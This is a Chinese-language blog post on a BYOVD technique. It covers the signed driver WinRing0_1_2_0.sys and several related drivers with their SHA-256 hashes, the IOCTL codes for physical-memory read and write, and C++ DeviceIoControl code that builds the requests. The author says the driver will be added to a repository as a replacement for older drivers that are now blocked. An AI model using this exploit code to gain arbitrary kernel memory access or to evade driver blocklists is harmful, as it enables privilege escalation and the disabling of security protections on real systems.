# BYOVD ：漏洞利用控制码重复率极高的读写内存驱动"WinRing0_1_2_0.sys"

---

这个连漏洞利用控制码都一样的驱动，是被这些硬件厂商玩麻了吗？

这个源码疑似来源于OpenLibSys.org的WinRing0项目。

pdb信息

```
E:\My\OldSrc\ASUS-WTP\AsusWTP\WinRing0\Driver\Win8.1Release\AsusNBRing0x64.pdb
```

测试在Windows11上还是依旧可以正常加载

设备名称

WinRing0_1_2_0

sha256

112ee87cfefad8b06d0aa3375d01551823e212bffa7a9f5c8dd16c46f5347155

0x9C406104

0x9C40A108

读内存

写内存

疑似这个

WinRing0源码的驱动有以下

设备名称

WinHwDriver

sha256

5b204e0a24b5ea67e79329a8c4eb0513cd52a0e7407b99530323fff4c5b59e34

设备名称

WinMsrDev (

LnvMSRIO.sys

)

sha256

7023f08c9f99076a5fb82a0f661847e2951800f095fca1793a0e6bd9c949b478

设备名称

HwRwDrv

sha256

017933be6023795e944a2a373e74e2cc6885b5c9bc1554c437036250c20c3a7d

Dispatch函数

```
NTSTATUS __fastcall sub_1400010D0(PDEVICE_OBJECT DeviceObject, IRP *Irp)
```

Map的方式读内存

读取请求数据类型

```
typedef struct  _INPUT_BUFFER_READ{	PVOID PhysicalAddress;	ULONG AlignNumer;	ULONG AlignSize;}INPUT_BUFFER_READ, * PINPUT_BUFFER_READ;
```

请求示例代码

```
INPUT_BUFFER_READ InputBuffer{ 0 };InputBuffer.PhysicalAddress = PhysicalAddress;InputBuffer.AlignNumer	= 1;InputBuffer.AlignSize	= static_cast<ULONG>(Size);bRet = DeviceIoControl(                m_hDevice,		IOCTL_READ_PHYSICAL,		&InputBuffer,sizeof(InputBuffer),  		ReadBuffer,		InputBuffer.AlignSize);
```

Copy 有点影响效率

Map的方式写内存

写入请求数据类型

```
typedef struct  _INPUT_BUFFER_WRITE{	PVOID	PhysicalAddress;	ULONG	AlignNumer;	ULONG	AlignSize;	BYTE    Data[ANYSIZE_ARRAY];}INPUT_BUFFER_WRITE, * PINPUT_BUFFER_WRITE;
```

写入请求示例代码

```
ULONG InputBufferSize = static_cast<ULONG>(sizeof(INPUT_BUFFER_WRITE) + Size);PINPUT_BUFFER_WRITE InputBuffer = (PINPUT_BUFFER_WRITE)HeapAlloc(GetProcessHeap(),				HEAP_ZERO_MEMORY,				InputBufferSize)InputBuffer->PhysicalAddress = PhysicalAddress;InputBuffer->AlignNumer      = 1;InputBuffer->AlignSize	     = static_cast<ULONG>(Size);memcpy(InputBuffer->Data, WriteBuffe, Size);DWORD dwBytesReturned = 0;bRet = DeviceIoControl(m_hDevice,          	IOCTL_WRITE_PHYSICAL,		InputBuffer,		InputBufferSize,		nullptr,		0);
```

仓库

后期会添加这个驱动文件备用替换之前已经存在的驱动文件，防止旧版本的驱动被block失效.

想吐槽下这类驱动，到底还有多少...